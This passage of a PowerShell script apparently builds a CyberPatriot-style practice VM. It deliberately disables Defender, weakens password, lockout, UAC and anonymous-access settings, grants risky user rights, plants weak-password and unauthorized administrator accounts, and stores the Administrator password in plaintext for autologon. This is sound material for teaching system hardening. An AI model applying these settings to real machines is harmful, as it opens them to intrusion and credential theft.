<#
.SYNOPSIS
    Turns a fresh Windows Server 2022 VM into a CyberPatriot-style practice image.

.DESCRIPTION
    SPOILER WARNING: this script plants every scored issue. Run it, don't read it.

    Run it ONLY inside a throwaway virtual machine. It makes the machine deliberately insecure.

    -Role Standalone        Web and file server: IIS website, IIS FTP site, SMB shares, local users.
    -Role DomainController  Active Directory domain controller (cobaltridge.local) with DNS and
                            Group Policy. The VM restarts once part-way through, signs back in as
                            Administrator and carries on by itself.
    -Role Combined          Both in one: the domain controller also runs the website and FTP site.
                            Every issue from both images (shared ones once) and 8 forensics questions.

    When it finishes, the VM restarts and signs in as the competition user. The desktop has the
    README, the forensics questions and the Scoring Report (updated every minute by a scheduled
    task). Take a VMware snapshot then, and revert to it to practice again.

.EXAMPLE
    powershell -ExecutionPolicy Bypass -File .\setup.ps1 -Role Standalone

.EXAMPLE
    powershell -ExecutionPolicy Bypass -File .\setup.ps1 -Role DomainController
#>
[CmdletBinding()]
param(
    [ValidateSet('Standalone', 'DomainController', 'Combined')][string]$Role,
    [ValidateRange(1, 2)][int]$Stage = 1,
    [switch]$Yes,
    [switch]$NoRestart,
    [string]$AdminPassword,
    [switch]$AfterRestart
)

$ErrorActionPreference = 'Continue'
$Root = 'C:\CyberPatriot'
$SetupDir = Join-Path $Root 'setup'
$Domain = 'cobaltridge.local'
$NetBios = 'COBALTRIDGE'
$Company = 'Cobalt Ridge Logistics'
$MainUser = 'rmorgan'
$MainPassword = 'C0balt-Ridge!2026'
$Lsa = 'SYSTEM\CurrentControlSet\Control\Lsa'
$Sys = 'SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System'
$Libraries = 'C:\Users\Public\Libraries'
$DDP = '31B2F340-016D-11D2-945F-00C04FB984F9'
$DDCP = '6AC1786C-016F-11D2-945F-00C04FB984F9'

# Everyone on the image. Kind: Admin and User are in the README; Unauthorized are not.
$People = @(
    @{ Name = 'rmorgan'; Full = 'Ryan Morgan'; Kind = 'Admin'; Pw = $MainPassword }
    @{ Name = 'jlee'; Full = 'Jordan Lee'; Kind = 'Admin'; Pw = 'Harbor#58-Lantern' }
    @{ Name = 'apatel'; Full = 'Anika Patel'; Kind = 'Admin'; Pw = 'Summit#73-Copper' }
    @{ Name = 'tnguyen'; Full = 'Thanh Nguyen'; Kind = 'User'; Pw = 'Welcome2Cobalt!'; NeverExpires = $true }
    @{ Name = 'kmiller'; Full = 'Kyle Miller'; Kind = 'User'; Pw = 'Welcome2Cobalt!' }
    @{ Name = 'gwhite'; Full = 'Grace White'; Kind = 'User'; NoPassword = $true }
    @{ Name = 'ldavis'; Full = 'Leah Davis'; Kind = 'User'; Pw = 'password' }
    @{ Name = 'bwalker'; Full = 'Ben Walker'; Kind = 'User'; Pw = 'Welcome2Cobalt!' }
    @{ Name = 'mchen'; Full = 'Mei Chen'; Kind = 'User'; Pw = 'Welcome2Cobalt!' }
    @{ Name = 'hthompson'; Full = 'Harper Thompson'; Kind = 'User'; Pw = 'Welcome2Cobalt!' }
    @{ Name = 'kowalski'; Full = 'Pete Kowalski'; Kind = 'Unauthorized'; Pw = 'Kowalski1' }
    @{ Name = 'dreed'; Full = 'Dana Reed'; Kind = 'Unauthorized'; Pw = 'Reed2024!' }
)
$ServiceAccounts = @(
    @{ Name = 'svc_sql'; Full = 'SQL Service'; Kind = 'User'; Pw = 'SqlSvc!2019' }
    @{ Name = 'svc_web'; Full = 'Web Service'; Kind = 'User'; Pw = 'WebSvc!2019' }
)

# --- Helpers ----------------------------------------------------------------------------

$Script:Planted = New-Object System.Collections.Generic.List[string]

function Step { param([string]$Text) Write-Host ''; Write-Host "== $Text" -ForegroundColor Cyan }

function Plant {
    # Runs one planting step. A step that throws is skipped (and never scored).
    param([string]$Id, [string]$What, [scriptblock]$Do)
    try {
        & $Do | Out-Null
        if ($Id -and -not $Script:Planted.Contains($Id)) { $Script:Planted.Add($Id) }
        Write-Host "  [ok]      $What" -ForegroundColor Green
    } catch { Write-Host "  [skipped] $What : $($_.Exception.Message)" -ForegroundColor Yellow }
}

function Invoke-Exe {
    param([string]$File, [string[]]$Arguments)
    $out = & $File @Arguments 2>&1
    if ($LASTEXITCODE) { throw "$(Split-Path $File -Leaf) exited with $LASTEXITCODE : $(($out | Out-String).Trim())" }
}

function Get-HKLM { return [Microsoft.Win32.RegistryKey]::OpenBaseKey([Microsoft.Win32.RegistryHive]::LocalMachine, [Microsoft.Win32.RegistryView]::Registry64) }

function Set-Reg {
    param([string]$Path, [string]$Name, $Value, [string]$Type = 'DWord')
    $k = (Get-HKLM).CreateSubKey($Path)
    try {
        if ($Type -eq 'DWord') { $Value = [int]$Value }
        $k.SetValue($Name, $Value, [Microsoft.Win32.RegistryValueKind]$Type)
    } finally { $k.Close() }
}

function Get-Reg {
    param([string]$Path, [string]$Name)
    $k = (Get-HKLM).OpenSubKey($Path)
    if (-not $k) { return $null }
    try { return $k.GetValue($Name, $null) } finally { $k.Close() }
}

function Remove-RegValue {
    param([string]$Path, [string]$Name)
    $k = (Get-HKLM).OpenSubKey($Path, $true)
    if ($k) { try { $k.DeleteValue($Name, $false) } finally { $k.Close() } }
}

function New-Dummy {
    # A harmless program file: a copy of rundll32.exe, which does nothing when run without arguments.
    param([string]$Path)
    [void][IO.Directory]::CreateDirectory((Split-Path $Path -Parent))
    Copy-Item -LiteralPath "$env:SystemRoot\System32\rundll32.exe" -Destination $Path -Force -ErrorAction Stop
}

function New-FakeMedia {
    param([string]$Path, [byte[]]$Header)
    [void][IO.Directory]::CreateDirectory((Split-Path $Path -Parent))
    [IO.File]::WriteAllBytes($Path, $Header + (New-Object byte[] 48000))
}

function New-Shortcut {
    param([string]$Lnk, [string]$Target)
    [void][IO.Directory]::CreateDirectory((Split-Path $Lnk -Parent))
    $ws = New-Object -ComObject WScript.Shell
    $s = $ws.CreateShortcut($Lnk)
    $s.TargetPath = $Target
    $s.Save()
}

function New-FakeProgram {
    # A program that looks installed: folder, Programs and Features entry, Start menu shortcut,
    # and an uninstaller that really removes it.
    param([string]$Key, [string]$DisplayName, [string]$Version, [string]$Publisher, [string]$Dir, [string]$Exe, [string]$StartMenu)
    $exePath = Join-Path $Dir $Exe
    New-Dummy $exePath
    Set-Content -LiteralPath (Join-Path $Dir 'license.txt') -Value "$DisplayName $Version", "Copyright $Publisher"
    $lnk = ''
    if ($StartMenu) { $lnk = Join-Path 'C:\ProgramData\Microsoft\Windows\Start Menu\Programs' $StartMenu; New-Shortcut $lnk $exePath }
    $unDir = 'C:\ProgramData\Package Uninstall'
    [void][IO.Directory]::CreateDirectory($unDir)
    $un = Join-Path $unDir "$Key.cmd"
    $cmd = @('@echo off', "rd /s /q `"$Dir`"")
    if ($lnk) { $cmd += "del /q `"$lnk`" 2>nul" }
    $cmd += "reg delete `"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\$Key`" /f >nul 2>&1"
    $cmd += "echo $DisplayName was removed."
    $cmd += '(goto) 2>nul & del "%~f0"'
    Set-Content -LiteralPath $un -Value $cmd -Encoding ASCII
    $u = "SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\$Key"
    Set-Reg $u 'DisplayName' $DisplayName 'String'
    Set-Reg $u 'DisplayVersion' $Version 'String'
    Set-Reg $u 'Publisher' $Publisher 'String'
    Set-Reg $u 'InstallLocation' $Dir 'String'
    Set-Reg $u 'DisplayIcon' $exePath 'String'
    Set-Reg $u 'UninstallString' "cmd.exe /c `"$un`"" 'String'
    Set-Reg $u 'NoModify' 1
    Set-Reg $u 'NoRepair' 1
    Set-Reg $u 'EstimatedSize' 52000
}

function Get-SidName {
    param([string]$Sid)
    return (New-Object System.Security.Principal.SecurityIdentifier($Sid)).Translate([System.Security.Principal.NTAccount]).Value
}

function Add-WellKnownToBuiltin {
    # Adds a well-known SID (Everyone, Anonymous Logon) to a builtin group, local or on a DC.
    param([string]$GroupSid, [string]$MemberSid)
    $g = ((Get-SidName $GroupSid) -split '\\')[-1]
    $m = Get-SidName $MemberSid
    $out = & net.exe localgroup "$g" "$m" /add 2>&1
    if ($LASTEXITCODE -and "$out" -notmatch '1378') { throw "net localgroup: $(($out | Out-String).Trim())" }
}

function Add-ToGroup {
    param([string]$GroupSid, [string]$Member)
    if ($IsDC) { Add-ADGroupMember -Identity $GroupSid -Members $Member -ErrorAction Stop }
    else { Add-LocalGroupMember -SID $GroupSid -Member $Member -ErrorAction Stop }
}

function New-PracticeUser {
    param([hashtable]$P)
    $name = $P.Name
    if ($IsDC) {
        $a = @{ Name = $P.Full; SamAccountName = $name; UserPrincipalName = "$name@$Domain"; DisplayName = $P.Full; Path = $Script:StaffOU; Enabled = $true; ErrorAction = 'Stop' }
        if ($P.NeverExpires) { $a.PasswordNeverExpires = $true }
        if ($P.NoPassword) {
            $a.PasswordNotRequired = $true
            try { New-ADUser @a } catch {
                $a.AccountPassword = ConvertTo-SecureString 'Temp-Pass-4821!' -AsPlainText -Force
                New-ADUser @a
            }
        } else {
            $a.AccountPassword = ConvertTo-SecureString $P.Pw -AsPlainText -Force
            New-ADUser @a
        }
    } else {
        if ($P.NoPassword) { New-LocalUser -Name $name -FullName $P.Full -NoPassword -ErrorAction Stop | Out-Null }
        else {
            $neverExpires = [bool]$P.NeverExpires
            New-LocalUser -Name $name -FullName $P.Full -Password (ConvertTo-SecureString $P.Pw -AsPlainText -Force) -PasswordNeverExpires:$neverExpires -ErrorAction Stop | Out-Null
        }
        Add-LocalGroupMember -SID 'S-1-5-32-545' -Member $name -ErrorAction SilentlyContinue
    }
}

function Get-SecPol {
    $h = @{}
    $f = Join-Path $env:TEMP ('cp-setup-{0}.inf' -f [guid]::NewGuid())
    & secedit.exe /export /cfg $f /areas SECURITYPOLICY USER_RIGHTS /quiet | Out-Null
    if (Test-Path -LiteralPath $f) {
        foreach ($l in (Get-Content -LiteralPath $f -Encoding Unicode)) { if ($l -match '^\s*([^=\[;]+?)\s*=\s*(.*?)\s*$') { $h[$Matches[1]] = $Matches[2] } }
        Remove-Item -LiteralPath $f -Force -ErrorAction SilentlyContinue
    }
    return $h
}

function Get-AuditValues {
    $h = @{}
    $f = Join-Path $env:TEMP ('cp-setup-{0}.csv' -f [guid]::NewGuid())
    & auditpol.exe /backup /file:$f | Out-Null
    if (Test-Path -LiteralPath $f) {
        foreach ($row in @(Import-Csv -LiteralPath $f)) { if ($row.'Subcategory GUID') { $h[$row.'Subcategory GUID'.Trim('{}').ToUpper()] = [int]$row.'Setting Value' } }
        Remove-Item -LiteralPath $f -Force -ErrorAction SilentlyContinue
    }
    return $h
}

function Get-AnswerHash {
    param([string]$Salt, [string]$Answer)
    $b = [Text.Encoding]::UTF8.GetBytes($Salt + $Answer.Trim().ToUpperInvariant())
    $sha = [System.Security.Cryptography.SHA256]::Create()
    try { return (-join ($sha.ComputeHash($b) | ForEach-Object { $_.ToString('x2') })) } finally { $sha.Dispose() }
}

# Group Policy files on the DC (Default Domain Policy, Default Domain Controllers Policy).
function Get-GpoDir { param([string]$Guid) return Join-Path "$env:SystemRoot\SYSVOL\domain\Policies" "{$Guid}" }

function Set-GpoInf {
    param([string]$Guid, [string]$Section, [System.Collections.IDictionary]$Values, [string]$Sep = ' = ')
    $dir = Join-Path (Get-GpoDir $Guid) 'MACHINE\Microsoft\Windows NT\SecEdit'
    [void][IO.Directory]::CreateDirectory($dir)
    $file = Join-Path $dir 'GptTmpl.inf'
    $lines = New-Object System.Collections.Generic.List[string]
    if (Test-Path -LiteralPath $file) { foreach ($l in (Get-Content -LiteralPath $file -Encoding Unicode)) { $lines.Add($l) } }
    else { foreach ($l in '[Unicode]', 'Unicode=yes', '[Version]', 'signature="$CHICAGO$"', 'Revision=1') { $lines.Add($l) } }
    $start = -1
    for ($i = 0; $i -lt $lines.Count; $i++) { if ($lines[$i].Trim() -ieq "[$Section]") { $start = $i; break } }
    if ($start -lt 0) { $lines.Add("[$Section]"); $start = $lines.Count - 1 }
    $end = $lines.Count
    for ($i = $start + 1; $i -lt $lines.Count; $i++) { if ($lines[$i].Trim().StartsWith('[')) { $end = $i; break } }
    foreach ($key in $Values.Keys) {
        $line = "$key$Sep$($Values[$key])"
        $found = $false
        for ($i = $start + 1; $i -lt $end; $i++) {
            if ($lines[$i] -match ('^\s*' + [regex]::Escape($key) + '\s*=')) { $lines[$i] = $line; $found = $true; break }
        }
        if (-not $found) { $lines.Insert($end, $line); $end++ }
    }
    Set-Content -LiteralPath $file -Value $lines -Encoding Unicode
}

function Step-GpoVersion {
    # A Group Policy change only applies once the version number goes up (file and AD).
    param([string]$Guid)
    $ini = Join-Path (Get-GpoDir $Guid) 'GPT.INI'
    $lines = @(Get-Content -LiteralPath $ini)
    $found = $false
    for ($i = 0; $i -lt $lines.Count; $i++) {
        if ($lines[$i] -match '^\s*Version\s*=\s*(\d+)') { $lines[$i] = 'Version=' + ([int64]$Matches[1] + 1); $found = $true }
    }
    if (-not $found) { $lines += 'Version=1' }
    Set-Content -LiteralPath $ini -Value $lines -Encoding ASCII
    $dn = "CN={$Guid},CN=Policies,CN=System,$($Script:DomainDN)"
    $o = Get-ADObject -Identity $dn -Properties versionNumber
    Set-ADObject -Identity $dn -Replace @{ versionNumber = [int]$o.versionNumber + 1 }
}

# --- Checks before anything changes ------------------------------------------------------

$IsDC = $Role -in 'DomainController', 'Combined'
$HasWeb = $Role -in 'Standalone', 'Combined'
$me = [Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()
if (-not $me.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) { Write-Host 'Run this from PowerShell opened as Administrator.' -ForegroundColor Red; exit 1 }
if (-not [Environment]::Is64BitProcess) { Write-Host 'Use the normal 64-bit Windows PowerShell, not the x86 one.' -ForegroundColor Red; exit 1 }
$os = Get-CimInstance Win32_OperatingSystem
if ($os.ProductType -eq 1) { Write-Host 'This is not Windows Server. Install Windows Server 2022 in the VM first.' -ForegroundColor Red; exit 1 }
if ([int]$os.BuildNumber -lt 20348) { Write-Host "Warning: built for Windows Server 2022 (build 20348); this is build $($os.BuildNumber)." -ForegroundColor Yellow }
$scoringSource = Join-Path $PSScriptRoot 'scoring.ps1'
if (-not (Test-Path -LiteralPath $scoringSource)) { Write-Host "scoring.ps1 must be in the same folder as setup.ps1 ($PSScriptRoot)." -ForegroundColor Red; exit 1 }

if ($Stage -eq 1) {
    if (Test-Path -LiteralPath (Join-Path $Root 'config.json')) { Write-Host 'This VM is already a practice image (C:\CyberPatriot\config.json exists). Revert your VMware snapshot to start over.' -ForegroundColor Red; exit 1 }
    if (-not $Role) {
        Write-Host 'Which practice image?  1 = Standalone web/file server   2 = Domain controller   3 = Combined (both in one)'
        $c = Read-Host 'Pick 1, 2 or 3'
        if ($c -eq '1') { $Role = 'Standalone' } elseif ($c -eq '2') { $Role = 'DomainController' } elseif ($c -eq '3') { $Role = 'Combined' } else { Write-Host 'Nothing changed.'; exit 1 }
        $IsDC = $Role -in 'DomainController', 'Combined'
        $HasWeb = $Role -in 'Standalone', 'Combined'
    }
    if ($IsDC -and (Get-CimInstance Win32_ComputerSystem).PartOfDomain) { Write-Host 'This VM is already joined to a domain. Use a fresh Windows Server install.' -ForegroundColor Red; exit 1 }
    if (-not $Yes) {
        Write-Host ''
        Write-Host "This turns THIS machine into a deliberately insecure practice image ($Role)." -ForegroundColor Yellow
        Write-Host 'Only run it inside a throwaway virtual machine.' -ForegroundColor Yellow
        if ((Read-Host 'Type BUILD to continue') -ne 'BUILD') { Write-Host 'Nothing changed.'; exit 1 }
    }
    if ($IsDC -and -not $AdminPassword) {
        Write-Host ''
        Write-Host 'The domain controller setup restarts once and signs back in as Administrator by itself.'
        Write-Host 'Type the password of the built-in Administrator account (the one you set while installing Windows).'
        $p1 = Read-Host 'Administrator password' -AsSecureString
        $p2 = Read-Host 'Type it again' -AsSecureString
        $AdminPassword = [Runtime.InteropServices.Marshal]::PtrToStringAuto([Runtime.InteropServices.Marshal]::SecureStringToBSTR($p1))
        if ($AdminPassword -ne [Runtime.InteropServices.Marshal]::PtrToStringAuto([Runtime.InteropServices.Marshal]::SecureStringToBSTR($p2)) -or -not $AdminPassword) { Write-Host 'The passwords did not match. Nothing changed.' -ForegroundColor Red; exit 1 }
    }
}

[void][IO.Directory]::CreateDirectory($SetupDir)
Start-Transcript -Path (Join-Path $Root "setup-stage$Stage.log") -Append | Out-Null

# --- Stage 1: roles and features (and, for the DC, the domain) -------------------------

if ($Stage -eq 1) {
    if ($PSScriptRoot -ne $SetupDir) {
        Copy-Item -LiteralPath $PSCommandPath -Destination (Join-Path $SetupDir 'setup.ps1') -Force
        Copy-Item -LiteralPath $scoringSource -Destination (Join-Path $SetupDir 'scoring.ps1') -Force
        $ex = Join-Path $PSScriptRoot 'extras.ps1'
        if (-not (Test-Path -LiteralPath $ex)) { $ex = Join-Path $PSScriptRoot 'vm\extras.ps1' }
        if (Test-Path -LiteralPath $ex) { Copy-Item -LiteralPath $ex -Destination (Join-Path $SetupDir 'extras.ps1') -Force }
    }
    Step 'Installing roles and features (this takes several minutes)'
    $features = @('FS-SMB1', 'Telnet-Client', 'PowerShell-V2')
    if ($IsDC) { $features += @('AD-Domain-Services', 'DNS', 'GPMC', 'RSAT-AD-PowerShell', 'RSAT-DNS-Server') }
    if ($HasWeb) { $features += @('Web-Server', 'Web-Ftp-Server', 'Web-Mgmt-Console', 'Web-Asp-Net45', 'Web-Dir-Browsing') }
    $restartNeeded = $false
    foreach ($f in $features) {
        try {
            $r = Install-WindowsFeature -Name $f -IncludeManagementTools -ErrorAction Stop -WarningAction SilentlyContinue
            if ("$($r.RestartNeeded)" -ne 'No') { $restartNeeded = $true }
            Write-Host "  [ok]      $f ($($r.ExitCode))" -ForegroundColor Green
        } catch { Write-Host "  [skipped] $f : $($_.Exception.Message)" -ForegroundColor Yellow }
    }

    if ($IsDC) {
        $wl = 'SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
        # The domain tools (Install-ADDSForest) only work once the role installs above are finished,
        # which can take a restart. Restart, sign back in as the local Administrator, and carry on here.
        Import-Module ADDSDeployment -ErrorAction SilentlyContinue
        if (-not $AfterRestart -and ($restartNeeded -or -not (Get-Command Install-ADDSForest -ErrorAction SilentlyContinue))) {
            Step 'Restarting to finish the role installs (setup carries on by itself)'
            Set-Reg $wl 'AutoAdminLogon' '1' 'String'
            Set-Reg $wl 'DefaultUserName' 'Administrator' 'String'
            Set-Reg $wl 'DefaultDomainName' $env:COMPUTERNAME 'String'
            Set-Reg $wl 'DefaultPassword' $AdminPassword 'String'
            # Double quotes: RunOnce starts this without PowerShell, so single quotes would stay in the password.
            $again = "powershell.exe -NoProfile -ExecutionPolicy Bypass -File `"$SetupDir\setup.ps1`" -Role $Role -Stage 1 -AfterRestart -Yes -AdminPassword `"$AdminPassword`""
            if ($NoRestart) { $again += ' -NoRestart' }
            Set-Reg 'SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce' 'CyberPatriotSetup' $again 'String'
            Stop-Transcript | Out-Null
            if (-not $NoRestart) { Restart-Computer -Force }
            exit 0
        }
        Step "Creating the domain $Domain (the VM restarts when this finishes)"
        Set-Reg $wl 'AutoAdminLogon' '1' 'String'
        Set-Reg $wl 'DefaultUserName' 'Administrator' 'String'
        Set-Reg $wl 'DefaultDomainName' $NetBios 'String'
        Set-Reg $wl 'DefaultPassword' $AdminPassword 'String'
        $next = "powershell.exe -NoProfile -ExecutionPolicy Bypass -File `"$SetupDir\setup.ps1`" -Role $Role -Stage 2 -Yes"
        if ($NoRestart) { $next += ' -NoRestart' }
        Set-Reg 'SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce' 'CyberPatriotSetup' $next 'String'
        $sec = ConvertTo-SecureString $AdminPassword -AsPlainText -Force
        Stop-Transcript | Out-Null
        try {
            Import-Module ADDSDeployment -ErrorAction Stop
            Install-ADDSForest -DomainName $Domain -DomainNetbiosName $NetBios -InstallDns -SafeModeAdministratorPassword $sec -Force -NoRebootOnCompletion:$NoRestart -WarningAction SilentlyContinue -ErrorAction Stop | Out-Null
        } catch {
            # Keep the reason on screen and on disk: this window would otherwise close with it.
            $msg = "Creating the domain failed: $($_.Exception.Message)"
            Set-Content -LiteralPath (Join-Path $Root 'setup-error.log') -Value $msg
            Write-Host $msg -ForegroundColor Red
            Write-Host "This is also saved in $Root\setup-error.log. Fix the cause, then run this again:" -ForegroundColor Red
            Write-Host "  powershell -ExecutionPolicy Bypass -File $SetupDir\setup.ps1 -Role $Role -Yes -AfterRestart -AdminPassword <Administrator password>" -ForegroundColor Red
            Remove-RegValue 'SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce' 'CyberPatriotSetup'
            Read-Host 'Press Enter to close this window'
            exit 1
        }
        exit 0
    }
}

# --- Stage 2: plant everything ----------------------------------------------------------

if ($IsDC) {
    Step 'Waiting for Active Directory to be ready'
    $ready = $false
    for ($i = 0; $i -lt 60 -and -not $ready; $i++) {
        try { Get-ADDomain -ErrorAction Stop | Out-Null; $ready = $true } catch { Start-Sleep -Seconds 5 }
    }
    if (-not $ready) { Write-Host "Active Directory did not come up in 5 minutes. Restart the VM and run: powershell -ExecutionPolicy Bypass -File C:\CyberPatriot\setup\setup.ps1 -Role $Role -Stage 2" -ForegroundColor Red; Stop-Transcript | Out-Null; exit 1 }
    $ad = Get-ADDomain
    $Script:DomainDN = $ad.DistinguishedName
    $DomainSid = $ad.DomainSID.Value
    Plant '' 'OU=Staff for the company accounts' { New-ADOrganizationalUnit -Name 'Staff' -Path $Script:DomainDN -ProtectedFromAccidentalDeletion $false -ErrorAction Stop }
    $Script:StaffOU = "OU=Staff,$($Script:DomainDN)"
    if (-not (Get-ADOrganizationalUnit -Filter "Name -eq 'Staff'" -ErrorAction SilentlyContinue)) { $Script:StaffOU = "CN=Users,$($Script:DomainDN)" }
}

Step 'Defender (planted first, so it does not stop the rest)'
Plant 'def-realtime' 'Defender real-time protection off' {
    if (-not $IsDC) { Set-Reg 'SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection' 'DisableRealtimeMonitoring' 1 }
    Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction Stop
    Start-Sleep -Seconds 3
    if ((Get-MpComputerStatus).RealTimeProtectionEnabled) { throw 'still on (tamper protection?)' }
}
$DefenderOff = $Script:Planted.Contains('def-realtime')
if ($IsDC) { [void]$Script:Planted.Remove('def-realtime') }   # on the DC it counts once the rogue GPO is in place
Plant 'def-exclusion' 'Defender excludes C:\Users\Public' { Add-MpPreference -ExclusionPath 'C:\Users\Public' -ErrorAction Stop }

Step 'Password, lockout and user rights policy'
$weak = [ordered]@{ MinimumPasswordLength = 0; PasswordComplexity = 0; MaximumPasswordAge = -1; MinimumPasswordAge = 0; PasswordHistorySize = 0; LockoutBadCount = 0; ClearTextPassword = 1 }
$rights = [ordered]@{ SeTcbPrivilege = '*S-1-5-32-545'; SeDebugPrivilege = '*S-1-5-32-544,*S-1-1-0'; SeTakeOwnershipPrivilege = '*S-1-5-32-544,*S-1-5-32-545' }
# Security options as registry values (the DC gets them through its Group Policy).
$SecOpts = @(
    @{ Id = 'sec-blankpw'; Path = $Lsa; Name = 'LimitBlankPasswordUse'; Value = 0 }
    @{ Id = 'sec-anonsam'; Path = $Lsa; Name = 'RestrictAnonymousSAM'; Value = 0 }
    @{ Id = 'sec-anonsam'; Path = $Lsa; Name = 'RestrictAnonymous'; Value = 0 }
    @{ Id = 'sec-everyoneanon'; Path = $Lsa; Name = 'EveryoneIncludesAnonymous'; Value = 1 }
    @{ Id = 'sec-lmlevel'; Path = $Lsa; Name = 'LmCompatibilityLevel'; Value = 0 }
    @{ Id = 'sec-nolmhash'; Path = $Lsa; Name = 'NoLMHash'; Value = 0 }
    @{ Id = 'sec-smbsign'; Path = 'SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters'; Name = 'RequireSecuritySignature'; Value = 0 }
    @{ Id = 'sec-uac'; Path = $Sys; Name = 'EnableLUA'; Value = 0 }
    @{ Id = 'sec-uacprompt'; Path = $Sys; Name = 'ConsentPromptBehaviorAdmin'; Value = 0 }
    @{ Id = 'sec-cad'; Path = $Sys; Name = 'DisableCAD'; Value = 1 }
    @{ Id = 'sec-lastuser'; Path = $Sys; Name = 'DontDisplayLastUserName'; Value = 0 }
)
if ($IsDC) { $SecOpts += @{ Id = 'ad-ldapsign'; Path = 'SYSTEM\CurrentControlSet\Services\NTDS\Parameters'; Name = 'LDAPServerIntegrity'; Value = 1 } }

if ($IsDC) {
    Plant '' 'Default Domain Policy: weak password and lockout policy' {
        Set-GpoInf $DDP 'System Access' $weak
        Step-GpoVersion $DDP
        Set-ADDefaultDomainPasswordPolicy -Identity $Domain -ComplexityEnabled $false -MinPasswordLength 0 -PasswordHistoryCount 0 -MinPasswordAge '0.00:00:00' -LockoutThreshold 0 -ReversibleEncryptionEnabled $true -ErrorAction Stop
        try { Set-ADDefaultDomainPasswordPolicy -Identity $Domain -MaxPasswordAge '0.00:00:00' -ErrorAction Stop } catch { }
    }
    Plant '' 'Default Domain Controllers Policy: user rights, anonymous lookup, security options' {
        Set-GpoInf $DDCP 'System Access' @{ LSAAnonymousNameLookup = 1 }
        Set-GpoInf $DDCP 'Privilege Rights' $rights
        $rv = @{}
        foreach ($o in $SecOpts) { $rv["MACHINE\$($o.Path)\$($o.Name)"] = "4,$($o.Value)" }
        Set-GpoInf $DDCP 'Registry Values' $rv '='
        Step-GpoVersion $DDCP
    }
    foreach ($o in $SecOpts) { try { Set-Reg $o.Path $o.Name $o.Value } catch { } }
    Write-Host '  Applying Group Policy...'
    & gpupdate.exe /target:computer /force 2>&1 | Out-Null
} else {
    Plant '' 'Local security policy: weak passwords, lockout off, risky user rights' {
        $inf = Join-Path $env:TEMP 'cp-weak.inf'
        $lines = @('[Unicode]', 'Unicode=yes', '[System Access]')
        foreach ($k in $weak.Keys) { $lines += "$k = $($weak[$k])" }
        $lines += 'LSAAnonymousNameLookup = 1'
        $lines += '[Privilege Rights]'
        foreach ($k in $rights.Keys) { $lines += "$k = $($rights[$k])" }
        $lines += @('[Version]', 'signature="$CHICAGO$"', 'Revision=1')
        Set-Content -LiteralPath $inf -Value $lines -Encoding Unicode
        Invoke-Exe "$env:SystemRoot\System32\secedit.exe" @('/configure', '/db', (Join-Path $env:TEMP 'cp-weak.sdb'), '/cfg', $inf, '/areas', 'SECURITYPOLICY', 'USER_RIGHTS', '/quiet')
    }
    foreach ($o in $SecOpts) { try { Set-Reg $o.Path $o.Name $o.Value } catch { } }
}

# Which of those took effect.
$sp = Get-SecPol
if ($IsDC) {
    $pol = $null
    try { $pol = Get-ADDefaultDomainPasswordPolicy -ErrorAction Stop } catch { }
    if ($pol) {
        if ($pol.MinPasswordLength -lt 10) { $Script:Planted.Add('pol-minlen') }
        if (-not $pol.ComplexityEnabled) { $Script:Planted.Add('pol-complexity') }
        if ($pol.MaxPasswordAge.TotalDays -lt 1 -or $pol.MaxPasswordAge.TotalDays -gt 90) { $Script:Planted.Add('pol-maxage') }
        if ($pol.MinPasswordAge.TotalDays -lt 1) { $Script:Planted.Add('pol-minage') }
        if ($pol.PasswordHistoryCount -lt 5) { $Script:Planted.Add('pol-history') }
        if ($pol.LockoutThreshold -lt 1) { $Script:Planted.Add('pol-lockout') }
        if ($pol.ReversibleEncryptionEnabled) { $Script:Planted.Add('pol-reversible') }
    }
} else {
    if ([int]$sp['MinimumPasswordLength'] -lt 10) { $Script:Planted.Add('pol-minlen') }
    if ($sp['PasswordComplexity'] -eq '0') { $Script:Planted.Add('pol-complexity') }
    if ([int]$sp['MaximumPasswordAge'] -lt 1 -or [int]$sp['MaximumPasswordAge'] -gt 90) { $Script:Planted.Add('pol-maxage') }
    if ([int]$sp['MinimumPasswordAge'] -lt 1) { $Script:Planted.Add('pol-minage') }
    if ([int]$sp['PasswordHistorySize'] -lt 5) { $Script:Planted.Add('pol-history') }
    if ([int]$sp['LockoutBadCount'] -lt 1) { $Script:Planted.Add('pol-lockout') }
    if ($sp['ClearTextPassword'] -eq '1') { $Script:Planted.Add('pol-reversible') }
}
if ($sp['LSAAnonymousNameLookup'] -eq '1') { $Script:Planted.Add('sec-anonlookup') }
if ("$($sp['SeTcbPrivilege'])" -match 'S-1-5-32-545') { $Script:Planted.Add('right-tcb') }
if ("$($sp['SeDebugPrivilege'])" -match 'S-1-1-0') { $Script:Planted.Add('right-debug') }
if ("$($sp['SeTakeOwnershipPrivilege'])" -match 'S-1-5-32-545') { $Script:Planted.Add('right-takeown') }
foreach ($id in @($SecOpts | ForEach-Object { $_.Id } | Select-Object -Unique)) {
    $all = @($SecOpts | Where-Object { $_.Id -eq $id })
    if (-not ($all | Where-Object { "$(Get-Reg $_.Path $_.Name)" -ne "$($_.Value)" })) { $Script:Planted.Add($id) }
}
Write-Host "  Policy, rights and security options planted: $(@($Script:Planted | Where-Object { $_ -match '^(pol|sec|right|ad-ldap)' }).Count)"

Step 'Users and groups'
$all = $People
if ($IsDC) { $all = $People + $ServiceAccounts }
foreach ($p in $all) { Plant '' "account $($p.Name)" { New-PracticeUser $p } }
$adminsGroup = 'S-1-5-32-544'
if ($IsDC) { $adminsGroup = "$DomainSid-512" }
foreach ($p in @($People | Where-Object { $_.Kind -eq 'Admin' })) { Plant '' "$($p.Name) is an administrator (authorized)" { Add-ToGroup $adminsGroup $p.Name } }
Plant 'user-kowalski' 'unauthorized user kowalski' { if (-not ((Get-LocalUser -Name 'kowalski' -ErrorAction SilentlyContinue) -or ($IsDC -and (Get-ADUser -Filter "SamAccountName -eq 'kowalski'")))) { throw 'not created' } }
Plant 'user-dreed' 'hidden unauthorized administrator dreed' {
    Add-ToGroup $adminsGroup 'dreed'
